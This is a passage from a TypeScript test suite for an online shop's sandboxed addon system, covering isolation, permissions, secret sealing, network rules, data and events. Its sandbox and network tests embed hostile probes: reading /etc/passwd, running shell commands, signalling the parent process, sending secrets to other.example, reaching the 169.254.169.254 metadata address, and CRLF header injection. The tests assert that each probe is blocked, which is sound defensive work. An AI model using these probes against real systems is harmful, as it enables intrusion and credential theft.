// Running addons for real: each test installs an addon through the API and lets it run in its own process.
import { after, test } from "node:test";
import assert from "node:assert/strict";
import { createServer, type IncomingMessage } from "node:http";
import type { AddressInfo } from "node:net";
import { appendFileSync, existsSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { AddonConfig } from "../src/addons/types.ts";
import { allowedBy, addonFetch } from "../src/addons/network.ts";
import { AddonProcess } from "../src/addons/process.ts";
import { createVault } from "../src/addons/secrets.ts";
import { addonFiles, b64, zip, type Files } from "./addon-helpers.ts";
import { make } from "./catalogue-helpers.ts";

const KEY = "a-test-key-that-is-long-enough";
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
async function until<T>(what: string, fn: () => Promise<T | false | null | undefined>, ms = 15_000): Promise<T> {
  for (const end = Date.now() + ms; Date.now() < end; await sleep(25)) { const v = await fn(); if (v) return v; }
  throw new Error(`timeout: ${what}`);
}

/** A service on this machine that remembers its requests. */
const seen: { method: string; url: string; headers: IncomingMessage["headers"]; body: string }[] = [];
let reply: (r: { method: string; url: string }) => { status: number; body: string; headers?: Record<string, string> } = () => ({ status: 200, body: "{}" });
const service = createServer((req, res) => { let body = ""; req.on("data", (d) => (body += d)).on("end", () => { const r = { method: req.method!, url: req.url!, headers: req.headers, body }; seen.push(r); const a = reply(r); res.writeHead(a.status, a.headers).end(a.body); }); });
await new Promise<void>((ok) => service.listen(0, "127.0.0.1", ok));
const HOST = `localhost:${(service.address() as AddressInfo).port}`;
const apps: { close(): Promise<unknown> }[] = [];
after(async () => { await Promise.all(apps.map((a) => a.close())); service.close(); service.closeAllConnections(); });

async function setup(over: Partial<AddonConfig> = {}) {
  const dir = over.dir ?? join(mkdtempSync(join(tmpdir(), "addons-")), "addons");
  const m = await make({ addons: { dir, npm: { blocked: [], audit: "off" }, secrets: { key: KEY, file: "unused" }, ...over } });
  apps.push(m.app);
  const ID = "/api/addons/acme.parcel";
  /** Installs an addon whose module is `code`, accepting every risk. */
  const install = async (code: string, man: Record<string, unknown> = {}, files: Files = {}) => {
    const z = b64(zip(addonFiles(man, { "index.js": code, ...files })));
    const accept = ((await m.api("POST", "/api/addons/review", { zip: z })).json().risks ?? []).map((r: { id: string }) => r.id);
    return m.api("POST", "/api/addons", { zip: z, accept });
  };
  const get = async () => (await m.api("GET", ID)).json();
  const log = async () => (await m.api("GET", `${ID}/log`)).json().items.map((l: { message: string }) => l.message).reverse() as string[];
  const order = async (productId: string, email = "a@b.io") => { const r = await m.app.inject({ method: "POST", url: "/api/shop/orders", payload: { items: [{ productId, qty: 1 }], customer: { name: "Ann", email, address: "1 Road" } } }); assert.equal(r.statusCode, 201, r.body); return r.json(); };
  const save = async (values: object, secrets: object = {}, extra: object = {}) => m.api("PUT", `${ID}/settings`, { values, secrets, version: (await m.api("GET", `${ID}/settings`)).json().version, ...extra });
  return { ...m, dir, ID, install, get, log, order, save };
}
/** An addon that answers by logging, so tests can look inside. */
const say = (body: string) => `export default { async onInstall(ctx, input) { ${body} } };`;
const schema = (properties: object, required: string[] = []) => ({ "settings.json": JSON.stringify({ type: "object", required, properties }) });

// ------------------------------------------------------------------ the sandbox

test("an addon's process can't reach the server: files, network, programs, the shop's process, its database, its secrets", async () => {
  process.env.AUTH_SECRET_FOR_TEST = "top-secret";
  const dbFile = join(mkdtempSync(join(tmpdir(), "db-")), "shop.sqlite");
  writeFileSync(dbFile, "");
  const s = await setup();
  const attempts: Record<string, string> = {
    env: "if (!Object.keys(process.env).some((k) => k.includes('SECRET'))) throw new Error('nothing there')",
    file: "(await import('node:fs')).readFileSync('/etc/passwd')",
    otherAddon: `(await import('node:fs')).readdirSync(${JSON.stringify(s.dir)})`,
    write: "(await import('node:fs')).writeFileSync('./x.txt', '1')",
    sqlite: `new (await import('node:sqlite')).DatabaseSync(${JSON.stringify(dbFile)})`,
    sqliteHook: `(await import('node:module')).registerHooks({ resolve: (s, c, n) => (s === 'x:q' ? { url: 'node:sqlite', shortCircuit: true } : n(s, c)) }); new (await import('x:q')).DatabaseSync(${JSON.stringify(dbFile)})`,
    fetch: `await fetch('http://${HOST}/')`, dns: "await (await import('node:dns/promises')).lookup('example.com')", udp: "await new Promise((ok, no) => import('node:dgram').then((d) => { const u = d.createSocket('udp4'); u.on('error', no); u.send('x', 9, '127.0.0.1', (e) => (e ? no(e) : ok())); }, no))",
    program: "(await import('node:child_process')).execSync('id')", thread: "new (await import('node:worker_threads')).Worker('1', { eval: true })",
    kill: "process.kill(process.ppid, 0)", killImport: "(await import('node:process')).kill(process.ppid, 0)", killRequire: "(await import('node:module')).createRequire(import.meta.url)('process').kill(process.ppid, 0)",
    debug: "process._debugProcess(process.ppid)", slow: "(await import('node:os')).setPriority(process.ppid, 19)", slowRequire: "(await import('node:module')).createRequire(import.meta.url)('os').setPriority(process.ppid, 19)",
    native: "process.dlopen({ exports: {} }, '/x.node')", binding: "process.binding('spawn_sync')", rawMessages: "process.send({ t: 'ask', id: 1, call: 1, op: 'orders.find', args: [{}] })",
  };
  const code = say(`const out = {}; ${Object.entries(attempts).map(([k, c]) => `try { ${c}; out.${k} = "GOT IT"; } catch (e) { out.${k} = "blocked"; }`).join("\n")} await ctx.log.info(JSON.stringify(out));`);
  const r = await s.install(code);
  assert.equal(r.statusCode, 201, r.body);
  const line = await until("log", async () => (await s.log()).find((l) => l.startsWith("{")));
  assert.deepEqual(JSON.parse(line), Object.fromEntries(Object.keys(attempts).map((k) => [k, "blocked"])));
  delete process.env.AUTH_SECRET_FOR_TEST;
});

test("it only gets what the manifest asked for, and never the shop's private fields or other addons' values", async () => {
  const s = await setup();
  const p = await s.product({ name: "Mug", price: 10 });
  const o = await s.order(p.id);
  await s.db.orders.update(o.id, { x_evil_corp__note: "secret of another addon" } as never);
  await s.db.customers.updateWhere((await s.db.customers.find({}))[0].id, {}, { set: { passwordHash: "scrypt$hash" } });
  const tries = (list: string[]) => say(`const out = []; ${list.map((c) => `try { out.push(JSON.stringify(await ${c})); } catch (e) { out.push(e.code); }`).join("\n")} ctx.log.info(JSON.stringify(out));`);
  const calls = ["ctx.orders.find()", "ctx.orders.setStatus('x', 'paid')", "ctx.products.find()", "ctx.products.update('x', {})", "ctx.customers.get('x')", "ctx.customers.update('x', {})", "ctx.data.collection('orders').find()", "ctx.data.collection('constructor').find()", "ctx.fields.set('order', 'x', {})", "ctx.secrets.read('x')", `ctx.fetch('http://${HOST}/')`];
  await s.install(tries(calls));
  assert.deepEqual(JSON.parse(await until("log", async () => (await s.log()).find((l) => l.startsWith("[")))), calls.map(() => "forbidden"));
  await s.api("DELETE", s.ID);

  const ok = ["ctx.orders.find({ status: 'pending' })", "ctx.customers.find()", "ctx.orders.find({ identityId: 'x' })", "ctx.customers.find({ passwordHash: { $gt: '' } })", "ctx.orders.find({}, { sort: { x_evil_corp__note: 1 } })", "ctx.orders.find({ $where: '1' })", "ctx.orders.find({ status: { $regex: '.*' } })", "ctx.orders.get({ $ne: null })"];
  await s.install(tries(ok), { capabilities: { data: ["orders.read", "customers.read"] } });
  const [orders, customers, ...rest] = JSON.parse(await until("log", async () => (await s.log()).find((l) => l.startsWith("["))));
  assert.match(orders, /"email":"a@b.io"/);
  assert.doesNotMatch(orders + customers, /evil|identityId|passwordHash|scrypt/);
  assert.deepEqual(rest, ["forbidden", "forbidden", "forbidden", "invalid", "invalid", "invalid"]);
});

// ------------------------------------------------------------------ lifecycle

test("install, turn off and on, upgrade and remove run the addon's hooks, in order and with what they need", async () => {
  const s = await setup();
  const code = (v: string) => `const l = (n) => async (ctx, input) => { await ctx.log.info(n + " ${v} " + JSON.stringify(input)); }; export default { onInstall: l("install"), onUpgrade: l("upgrade"), onEnable: l("enable"), onDisable: l("disable"), onUninstall: async (ctx, i) => { if (!i.eraseData) throw new Error("the service didn't answer"); } };`;
  const hooks = async () => (await s.log()).filter((l) => /^(install|upgrade|enable|disable) /.test(l));
  await s.install(code("1.0.0"));
  assert.deepEqual(await hooks(), ['install 1.0.0 {"keptData":false}', "enable 1.0.0 {}"]);
  assert.equal((await s.get()).status, "on");
  assert.equal((await s.api("POST", `${s.ID}/disable`)).json().addon.status, "off");
  await s.install(code("1.1.0"), { version: "1.1.0" });
  assert.equal((await s.get()).status, "off", "an upgrade doesn't turn it on");
  assert.equal((await s.api("POST", `${s.ID}/enable`)).json().addon.status, "on");
  assert.deepEqual((await hooks()).slice(2), ["disable 1.0.0 {}", 'upgrade 1.1.0 {"from":"1.0.0"}', "enable 1.1.0 {}"]);
  await s.install(code("1.2.0"), { version: "1.2.0" });
  assert.deepEqual((await hooks()).slice(5), ['upgrade 1.2.0 {"from":"1.1.0"}'], "it stays on, without being enabled again");
  const r = await s.api("DELETE", s.ID);
  assert.match(r.json().notice, /Acme Parcel says: the service didn't answer/);
  assert.equal((await s.api("GET", s.ID)).statusCode, 404, "an addon can't keep itself installed");
  const changes = (await s.db.audit.find({ entity: "addon" }, { sort: { at: 1 } })).map((a) => a.action);
  assert.deepEqual(changes, ["install", "disable", "upgrade", "enable", "upgrade", "uninstall"]);
});

test("code that doesn't start, or a hook that fails, installs nothing; a failed upgrade keeps the old version running", async () => {
  const s = await setup();
  const storage = { collections: { things: {} } };
  for (const [code, man, re] of [
    ["import './gone.js'; export default {};", {}, /gone\.js/], ["export default {", {}, /Unexpected/], ["export const x = 1;", {}, /default export/], ["process.exit(3)", {}, /code 3/],
    ["export default {};", { events: ["order.placed"] }, /no handler for .*order\.placed/], [say("await ctx.data.collection('things').insert({ a: 1 }); throw new Error('Acme is closed');"), {}, /Acme is closed/],
  ] as const) {
    const r = await s.install(code, { storage, ...man });
    assert.ok([400, 422].includes(r.statusCode), r.body);
    assert.match(JSON.stringify(r.json().issues), re);
    assert.equal((await s.api("GET", "/api/addons")).json().items.length + (await s.api("GET", "/api/addons")).json().kept.length, 0);
    assert.equal(existsSync(join(s.dir, "acme.parcel")), false);
  }
  assert.equal(await s.db.store.collection("addon_acme_parcel__things").count(), 0, "what a failed installation stored is gone");
  const events = { "order.placed": "async (ctx, e) => { await ctx.log.info('v1 saw ' + e.data.orderId); }" };
  await s.install(`export default { events: { "order.placed": ${events["order.placed"]} } };`, { events: ["order.placed"], storage });
  const bad = await s.install("export default { onUpgrade() { throw new Error('cannot read the old data'); }, events: { 'order.placed'() {} } };", { version: "2.0.0", events: ["order.placed"], storage });
  assert.deepEqual([bad.statusCode, bad.json().error], [422, "Acme Parcel says: cannot read the old data"]);
  assert.deepEqual([(await s.get()).manifest.version, (await s.get()).status], ["1.0.0", "on"]);
  const o = await s.order((await s.product({ name: "Mug" })).id);
  await until("the old version still works", async () => (await s.log()).includes(`v1 saw ${o.id}`));
});

test("if it can't be turned on it stays off and says why; trying again works", async () => {
  const s = await setup();
  const code = `export default { async onEnable(ctx) { const r = await ctx.fetch("http://${HOST}/hello"); if (!r.ok) throw new Error("Acme answered " + r.status); } };`;
  reply = () => ({ status: 503, body: "" });
  const r = await s.install(code, { capabilities: { network: [HOST] } });
  assert.equal(r.statusCode, 201);
  assert.deepEqual([r.json().status, r.json().notice], ["off", "It stays off. Acme Parcel says: Acme answered 503"]);
  reply = () => ({ status: 200, body: "{}" });
  assert.deepEqual((await s.api("POST", `${s.ID}/enable`)).json().notice, null);
  assert.equal((await s.get()).status, "on");
});

test("an addon installed before addons could run is off; turning it on sets it up first", async () => {
  const s = await setup();
  await s.install(say("await ctx.log.info('set up')"));
  const { enabled: _e, settings: _s, setUp: _u, active: _a, halted: _h, pausedUntil: _p, ...old } = (await s.db.addons.get("acme.parcel"))!;
  await s.db.addons.delete(old.id); await s.db.addonState.delete(old.id); await s.db.addons.insert(old as never);
  assert.deepEqual([(await s.get()).status, (await s.get()).enabled], ["off", false]);
  assert.equal((await s.api("POST", `${s.ID}/enable`)).json().addon.status, "on");
  assert.equal((await s.log()).filter((l) => l === "set up").length, 2);
});

// ------------------------------------------------------------------ settings and secrets

test("settings: required ones first, then the addon checks them, then they are saved; secrets never come back", async () => {
  const s = await setup();
  const code = `export default { async onConfigure(ctx, { settings, changedSecrets }) { const r = await ctx.fetch("http://${HOST}/check", { headers: { authorization: "Bearer {{secret:apiKey}}" } }); if (r.status === 401) throw new Error("this API key isn't valid"); if (settings.sender === "no@no.io") throw new Error("unknown sender"); },
    async onEnable(ctx) { await ctx.log.info("enabled with " + JSON.stringify(await ctx.settings.get())); } };`;
  const man = { settings: "settings.json", capabilities: { network: [HOST] } };
  const files = schema({ apiKey: { type: "string", writeOnly: true, title: "API key" }, sender: { type: "string", format: "email" }, price: { type: "number", default: 4.99 } }, ["apiKey", "sender"]);
  const r = await s.install(code, man, files);
  assert.deepEqual([r.json().status, r.json().missing, r.json().hasSettings], ["waiting", ["apiKey", "sender"], true]);
  const v = (await s.api("GET", `${s.ID}/settings`)).json();
  assert.deepEqual([v.values, v.secrets, v.fields.map((f: { key: string }) => f.key)], [{ price: 4.99 }, { apiKey: { set: false, usable: false, at: null } }, ["apiKey", "sender", "price"]]);

  reply = (q) => ({ status: seen.at(-1)!.headers.authorization === "Bearer sk_live_right" ? 200 : 401, body: q.url });
  const invalid = await s.save({ sender: "nope", price: "free", extra: 1 });
  assert.equal(invalid.statusCode, 400);
  assert.deepEqual(invalid.json().fields.map((f: { field: string }) => f.field).sort(), ["apiKey", "extra", "price", "sender"]);
  const wrong = await s.save({ sender: "a@b.io" }, { apiKey: "sk_live_wrong" });
  assert.deepEqual([wrong.statusCode, wrong.json().error], [422, "Acme Parcel says: this API key isn't valid"]);
  assert.equal((await s.api("GET", `${s.ID}/settings`)).json().secrets.apiKey.set, false, "what the addon refused isn't saved");
  const ok = await s.save({ sender: "a@b.io", price: 3 }, { apiKey: " sk_live_right\n" });
  assert.equal(ok.statusCode, 200, ok.body);
  assert.deepEqual([ok.json().addon.status, ok.json().settings.secrets.apiKey.set, ok.json().settings.values], ["on", true, { price: 3, sender: "a@b.io" }]);
  assert.ok((await s.log()).includes('enabled with {"price":3,"sender":"a@b.io"}'), "turned on as soon as its settings are complete, and settings never contain secrets");

  // Nothing the shop stores or sends has the key in it.
  const everything = JSON.stringify([await s.db.addonState.find({}), await s.db.addons.find({}), await s.db.audit.find({}), await s.db.activity.find({}), await s.db.addonLog.find({}), ok.json(), (await s.api("GET", `${s.ID}/settings`)).json()]);
  assert.doesNotMatch(everything, /sk_live/);
  const a = (await s.db.audit.find({ action: "settings" })).at(-1)!;
  assert.deepEqual(a.after, { values: { sender: "a@b.io", price: 3 }, secretsChanged: ["apiKey"] });

  // Later changes keep the key unless a new one is typed; two people editing don't overwrite each other.
  assert.equal((await s.save({ sender: "c@d.io" })).statusCode, 200);
  assert.equal((await s.save({ sender: "no@no.io" })).statusCode, 422);
  assert.equal((await s.save({ sender: "no@no.io" }, {}, { skipCheck: true })).statusCode, 200, "the owner can save without the addon's blessing");
  assert.equal((await s.save({ sender: "a@b.io" }, {}, { version: 1 })).json().code, "version_conflict");
  assert.equal((await s.save({ sender: "a@b.io" }, { apiKey: null })).statusCode, 400, "a required secret can't be removed");
});

test("a key only goes where the manifest says, and only an addon that may read it sees it", async () => {
  const s = await setup();
  const files = schema({ apiKey: { type: "string", writeOnly: true } });
  const code = `export default { async onConfigure(ctx) {
    await ctx.fetch("http://${HOST}/a?key={{secret:apiKey}}", { method: "POST", headers: { "x-key": "{{secret:apiKey}}", host: "evil.example" }, basicAuth: { user: "shop", password: "{{secret:apiKey}}" }, body: JSON.stringify({ k: "{{secret:apiKey}}" }) });
    const out = []; for (const f of [() => ctx.secrets.read("apiKey"), () => ctx.fetch("http://other.example/?{{secret:apiKey}}"), () => ctx.fetch("http://{{secret:apiKey}}.example/"), () => ctx.fetch("http://${HOST}/{{secret:nope}}")]) try { out.push(await f()); } catch (e) { out.push(e.code); }
    await ctx.log.info(JSON.stringify(out)); } };`;
  seen.length = 0; reply = () => ({ status: 200, body: "{}" });
  for (const [caps, first] of [[{ network: [HOST] }, "forbidden"], [{ network: [HOST], secrets: ["read"] }, "k&y/1"]] as const) {
    await s.install(code, { settings: "settings.json", capabilities: caps }, files);
    const r = await s.save({}, { apiKey: "k&y/1" });
    assert.equal(r.statusCode, 200, r.body);
    const q = seen.at(-1)!;
    assert.deepEqual([q.url, q.headers["x-key"], q.headers.authorization, q.headers.host, q.body], ["/a?key=k%26y%2F1", "k&y/1", `Basic ${Buffer.from("shop:k&y/1").toString("base64")}`, HOST, '{"k":"k&y/1"}']);
    assert.deepEqual(JSON.parse((await s.log()).filter((l) => l.startsWith("[")).at(-1)!), [first, "forbidden", "network", "invalid"]);
    await s.api("DELETE", `${s.ID}?eraseData=true`);
  }
});

test("secrets are useless without this server's key, can't be moved, and have to be typed again with another key", async () => {
  const dir = mkdtempSync(join(tmpdir(), "key-")), file = join(dir, "secrets.key");
  const v = createVault({ file }), sealed = await v.seal("acme.parcel", "apiKey", "sk_live_1");
  assert.equal(statSync(file).mode & 0o777, 0o600);
  assert.notEqual(sealed, await v.seal("acme.parcel", "apiKey", "sk_live_1"), "the same key looks different each time");
  assert.equal(await createVault({ file }).open("acme.parcel", "apiKey", sealed), "sk_live_1", "after a restart");
  for (const [a, n, x] of [["evil.corp", "apiKey", sealed], ["acme.parcel", "other", sealed], ["acme.parcel", "apiKey", sealed.slice(0, -3) + "AAA"], ["acme.parcel", "apiKey", "garbage"]]) assert.equal(await v.open(a, n, x), null);
  assert.equal(await createVault({ file: "none", key: KEY }).open("acme.parcel", "apiKey", sealed), null);
  assert.equal(await createVault({ file: join(dir, "never-made") }).open("acme.parcel", "apiKey", sealed), null);
  assert.throws(() => createVault({ file, key: "short" }), /SECRETS_KEY/);

  const s = await setup();
  await s.install("export default {};", { settings: "settings.json" }, schema({ apiKey: { type: "string", writeOnly: true, title: "API key" } }, ["apiKey"]));
  await s.save({}, { apiKey: "sk_live_1" });
  assert.equal((await s.get()).status, "on");
  const st = (await s.db.addonState.get("acme.parcel"))!;
  await s.db.addonState.update(st.id, { secrets: { apiKey: { sealed, at: "2026-01-01" } } }); // as after restoring a backup on another server
  assert.deepEqual([(await s.get()).status, (await s.get()).missing], ["waiting", ["apiKey"]]);
  assert.deepEqual((await s.api("GET", `${s.ID}/settings`)).json().secrets.apiKey, { set: true, usable: false, at: "2026-01-01" });
  assert.match((await s.save({})).json().fields[0].message, /type it again/);
  assert.equal((await s.save({}, { apiKey: "sk_live_2" })).json().addon.status, "on");
});

// ------------------------------------------------------------------ network rules

test("which addresses a manifest entry allows", () => {
  const ok = (u: string, hosts: string[]) => !!allowedBy(new URL(u), hosts);
  for (const [u, h] of [["https://api.acme.dev/x", "api.acme.dev"], ["https://API.ACME.dev/", "api.acme.dev"], ["https://a.b.acme.dev/", "*.acme.dev"], ["https://x.dev:8443/", "x.dev:8443"], ["https://x.dev/", "x.dev:443"], ["https://anything.example/", "*"], ["http://localhost:4010/", "localhost:4010"]]) assert.ok(ok(u, [h]), `${u} ${h}`);
  for (const [u, h] of [["https://acme.dev/", "*.acme.dev"], ["https://evilacme.dev/", "*.acme.dev"], ["https://api.acme.dev.evil.io/", "api.acme.dev"], ["https://x.dev:8443/", "x.dev"], ["https://x.dev:22/", "*"], ["http://localhost/", "*"], ["http://127.0.0.1/", "*"], ["http://[::1]/", "*"], ["http://169.254.169.254/", "*"], ["http://localhost:5432/", "localhost:4010"]]) assert.ok(!ok(u, [h]), `${u} ${h}`);
});

test("a public name that points inside the network is refused; plain http only works inside it; answers are limited", async () => {
  const none = async () => "";
  const go = (u: string, hosts: string[], net = {}, o = {}) => addonFetch(u, o, hosts, none, net).then((r) => r.status, (e) => e.code);
  const to = (address: string) => ({ resolve: async () => [{ address, family: 4 }] });
  assert.equal(await go("https://api.acme.dev/", ["api.acme.dev"], to("127.0.0.1")), "forbidden");
  assert.equal(await go("https://api.acme.dev/", ["*"], to("169.254.169.254")), "forbidden");
  assert.equal(await go("https://api.acme.dev/", ["api.acme.dev"], { resolve: async () => [{ address: "93.184.216.34", family: 4 }, { address: "10.0.0.1", family: 4 }] }), "forbidden");
  assert.equal(await go("http://api.acme.dev/", ["api.acme.dev"]), "network");
  for (const u of ["file:///etc/passwd", "ftp://x.dev/", "https://user:pw@x.dev/", "nonsense"]) assert.equal(await go(u, ["*"]), "network", u);
  reply = () => ({ status: 302, body: "", headers: { location: "http://127.0.0.1:1/" } });
  assert.equal(await go(`http://${HOST}/`, [HOST]), 302, "redirects aren't followed");
  reply = () => ({ status: 200, body: "x".repeat(6 * 1024 * 1024) });
  assert.equal(await go(`http://${HOST}/`, [HOST]), "network");
  reply = () => ({ status: 200, body: "{}" });
  assert.equal(await go(`http://${HOST}/`, [HOST], {}, { headers: { "x-a": "b\r\nx-evil: 1" } }), "network");
  assert.equal(await go("http://localhost:1/", ["localhost:1"]), "network");
});

test("a name that lists an IPv6 address first still reaches a service that only listens on IPv4", async () => {
  reply = () => ({ status: 200, body: "{}" });
  const v6First = { resolve: async () => [{ address: "::1", family: 6 }, { address: "127.0.0.1", family: 4 }] };
  const r = await addonFetch(`http://${HOST}/`, {}, [HOST], async () => "", v6First);
  assert.equal(r.status, 200);
});

// ------------------------------------------------------------------ data

const SHIP = { storage: { collections: { shipments: { indexes: [{ fields: ["orderId"], unique: true }, { fields: ["status", "at"] }] } }, fields: { order: { shipmentId: { type: "string", title: "Shipment", index: true }, boxes: { type: "integer", minimum: 1 } } } } };
test("its own tables and its values on orders: unique rules, all or nothing, shown to staff, hidden from the shop", async () => {
  const s = await setup();
  const o = await s.order((await s.product({ name: "Mug" })).id);
  await s.install(say(`const c = ctx.data.collection("shipments"), id = ${JSON.stringify(o.id)}, out = []; const t = async (f) => { try { return await f(); } catch (e) { return e.code; } };
    await ctx.data.batch([{ op: "insert", collection: "shipments", doc: { id: "s1", orderId: id, status: "new", at: 1 } }, { op: "setFields", record: "order", id, values: { shipmentId: "S-1", boxes: 2 } }]);
    out.push(await t(() => c.insert({ orderId: id })));
    out.push(await t(() => ctx.data.batch([{ op: "insert", collection: "shipments", doc: { id: "s2", orderId: "other" } }, { op: "setFields", record: "order", id: "no-such-order", values: { shipmentId: "S-2" } }])));
    out.push(await c.count(), await c.find({ status: "new", at: { $gte: 1 } }, { sort: { at: -1 }, limit: 5 }));
    out.push(await ctx.fields.get("order", id), await ctx.fields.find("order", { shipmentId: "S-1" }));
    out.push(await t(() => ctx.fields.set("order", id, { boxes: 0 })), await t(() => ctx.fields.set("order", id, { colour: "red" })), await ctx.fields.set("order", id, { boxes: null }), await ctx.fields.get("order", "nope"));
    out.push(await c.updateWhere("s1", { status: "new" }, { set: { status: "sent" }, inc: { tries: 1 } }), await c.updateWhere("s1", { status: "new" }, { set: { status: "x" } }), await c.delete("nope"));
    out.push(await t(() => c.insert({ "a.b": 1 })), await t(() => c.insert({ big: "x".repeat(300000) })), await t(() => c.deleteWhere({})), await t(() => c.find({}, { limit: "all" })));
    await ctx.log.info(JSON.stringify(out));`), SHIP);
  const out = JSON.parse(await until("log", async () => (await s.log()).find((l) => l.startsWith("["))));
  assert.deepEqual(out, ["duplicate", "no_match", 1, [{ id: "s1", orderId: o.id, status: "new", at: 1 }], { shipmentId: "S-1", boxes: 2 }, [{ id: o.id, values: { shipmentId: "S-1", boxes: 2 } }], "invalid", "invalid", { shipmentId: "S-1" }, null,
    { id: "s1", orderId: o.id, status: "sent", at: 1, tries: 1 }, null, false, "invalid", "too_big", "invalid", "invalid"]);
  const [order] = (await s.api("GET", "/api/orders")).json();
  assert.deepEqual(order.addons, [{ addon: "acme.parcel", name: "Acme Parcel", items: [{ title: "Shipment", value: "S-1" }] }]);
  assert.ok(!Object.keys(order).some((k) => k.startsWith("x_")));
  assert.deepEqual((await s.get()).storage, { collections: [{ name: "shipments", count: 1 }], fields: [{ record: "order", title: "Shipment" }, { record: "order", title: "boxes" }] });
  assert.doesNotMatch((await s.app.inject(`/shop/order/${o.id}`)).body, /S-1/);
});

test("removing keeps the data unless it is erased; kept data is found again by a later installation, or erased on its own", async () => {
  const s = await setup();
  const o = await s.order((await s.product({ name: "Mug" })).id);
  const files = schema({ note: { type: "string" }, apiKey: { type: "string", writeOnly: true } });
  const code = `export default { async onInstall(ctx, input) { const c = ctx.data.collection("shipments"); await ctx.log.info("install " + JSON.stringify(input) + " " + (await c.count())); if (!input.keptData) { await c.insert({ id: "s1", orderId: "x" }); await ctx.fields.set("order", ${JSON.stringify(o.id)}, { shipmentId: "S-1" }); } }, async onUpgrade(ctx, { from }) { await ctx.log.info("upgrade from " + from); } };`;
  const man = { ...SHIP, settings: "settings.json" };
  await s.install(code, man, files);
  await s.save({ note: "hello" }, { apiKey: "sk" });
  await s.api("DELETE", s.ID);
  const kept = (await s.api("GET", "/api/addons")).json().kept;
  assert.deepEqual([kept.length, kept[0].id, kept[0].version], [1, "acme.parcel", "1.0.0"]);
  assert.deepEqual((await s.db.addonState.get("acme.parcel"))!.secrets, {}, "secrets never stay behind");
  await s.install(code, { ...man, version: "1.1.0" }, files);
  assert.deepEqual((await s.log()).filter((l) => /^(install|upgrade from)/.test(l)), ["upgrade from 1.0.0", 'install {"keptData":true} 1']);
  assert.equal((await s.api("GET", `${s.ID}/settings`)).json().values.note, "hello");
  assert.equal((await s.api("DELETE", `${s.ID}/data`)).statusCode, 409, "not while it is installed");

  await s.api("DELETE", s.ID);
  assert.equal((await s.api("DELETE", `${s.ID}/data`)).statusCode, 204);
  const gone = async () => {
    assert.equal((await s.api("GET", "/api/addons")).json().kept.length, 0);
    assert.equal(await s.db.store.collection("addon_acme_parcel__shipments").count(), 0);
    assert.ok(!JSON.stringify(await s.db.orders.get(o.id)).includes("x_acme"));
  };
  await gone();
  await s.install(code, man, files);
  await s.api("DELETE", `${s.ID}?eraseData=true`);
  await gone();
});

test("an upgrade can fix its data before new rules apply; if the data still breaks them, the old version stays", async () => {
  const s = await setup();
  const v1 = { storage: { collections: { shipments: {} } } }, v2 = { version: "2.0.0", storage: { collections: { shipments: { indexes: [{ fields: ["orderId"], unique: true }] } } } };
  await s.install(say('const c = ctx.data.collection("shipments"); await c.insert({ id: "a", orderId: "1" }); await c.insert({ id: "b", orderId: "1" });'), v1);
  const bad = await s.install("export default { async onUpgrade() {} };", v2);
  assert.deepEqual([bad.statusCode, /must be unique/.test(bad.json().error)], [422, true]);
  assert.equal((await s.get()).manifest.version, "1.0.0");
  const ok = await s.install('export default { async onUpgrade(ctx) { await ctx.data.collection("shipments").delete("b"); } };', v2);
  assert.equal(ok.statusCode, 200, ok.body);
  await assert.rejects(() => s.db.store.collection("addon_acme_parcel__shipments").insert({ id: "c", orderId: "1" }));
});

test("changes an addon makes in the shop follow the shop's rules, are recorded under its name, and don't come back to it as events", async () => {
  const s = await setup();
  const p = await s.product({ name: "Mug", price: 10 });
  const man = { events: ["product.changed", "order.placed", "order.status_changed"], capabilities: { data: ["orders.read", "orders.write", "products.write", "customers.write", "customers.read"] } };
  await s.install(`export default { events: { "product.changed": (ctx, e) => ctx.log.info("product " + e.data.productIds), "order.status_changed": (ctx, e) => ctx.log.info(e.data.from + " to " + e.data.to),
    async "order.placed"(ctx, e) { const o = await ctx.orders.setStatus(e.data.orderId, "paid"); await ctx.products.update(o.lines[0].productId, { name: "Sold mug" }); const err = await ctx.products.update(o.lines[0].productId, { price: -1 }).catch((x) => x.message); const [c] = await ctx.customers.find({ email: o.customer.email }); await ctx.customers.update(c.id, { address: "2 Road" }); await ctx.log.info("done " + err); } } };`, man);
  const o = await s.order(p.id);
  await until("done", async () => (await s.log()).find((l) => l.startsWith("done")));
  assert.match((await s.log()).find((l) => l.startsWith("done"))!, /price/);
  assert.deepEqual([(await s.db.orders.get(o.id))!.status, (await s.db.products.get(p.id))!.name, (await s.db.customers.find({}))[0].address], ["paid", "Sold mug", "2 Road"]);
  assert.deepEqual((await s.db.audit.find({ userId: "addon:acme.parcel" })).map((a) => `${a.action} ${a.entity}`).sort(), ["status order", "update customer", "update product"]);
  await s.api("PATCH", `/api/orders/${o.id}`, { status: "shipped" });
  await s.api("PATCH", `/api/products/${p.id}`, { name: "Mug again", version: (await s.db.products.get(p.id))!.version });
  await until("events by others arrive", async () => { const l = await s.log(); return l.includes("paid to shipped") && l.includes(`product ${p.id}`); });
  assert.ok(!(await s.log()).includes("pending to paid"));
});

// ------------------------------------------------------------------ events

test("events wait while an addon is off duty, are tried again when it fails, and the owner can retry", async () => {
  const s = await setup();
  const p = await s.product({ name: "Mug", stock: 100 });
  const before = await s.order(p.id);
  const code = `export default { events: { async "order.placed"(ctx, e) { const r = await ctx.fetch("http://${HOST}/o/" + e.data.orderId + "?" + e.id + "&" + e.attempt); if (!r.ok) throw new Error("Acme answered " + r.status); } } };`;
  seen.length = 0; reply = () => ({ status: 200, body: "" });
  await s.install(code, { events: ["order.placed"], capabilities: { network: [HOST] }, settings: "settings.json" }, schema({ key: { type: "string" } }, ["key"]));
  const waiting = await s.order(p.id);
  await sleep(150);
  assert.equal(seen.length, 0, "its settings aren't complete, so the event waits");
  assert.equal((await s.api("GET", `${s.ID}/events`)).json().counts.pending, 1);
  await s.save({ key: "x" });
  await until("the waiting event arrives", async () => seen.some((q) => q.url.startsWith(`/o/${waiting.id}`)));
  assert.ok(!seen.some((q) => q.url.includes(before.id)), "orders from before it was installed are none of its business");

  reply = () => ({ status: 500, body: "" });
  const o = await s.order(p.id);
  const failing = await until("first failure", async () => (await s.db.addonDeliveries.find({ state: "pending" })).find((d) => d.error));
  assert.deepEqual([failing.error, failing.attempts], ["Acme answered 500", 1]);
  assert.ok(Date.parse(failing.nextAt) - Date.now() > 5000, "the next attempt is later");
  // The last attempt.
  await s.db.addonDeliveries.update(failing.id, { attempts: 7, nextAt: new Date().toISOString() });
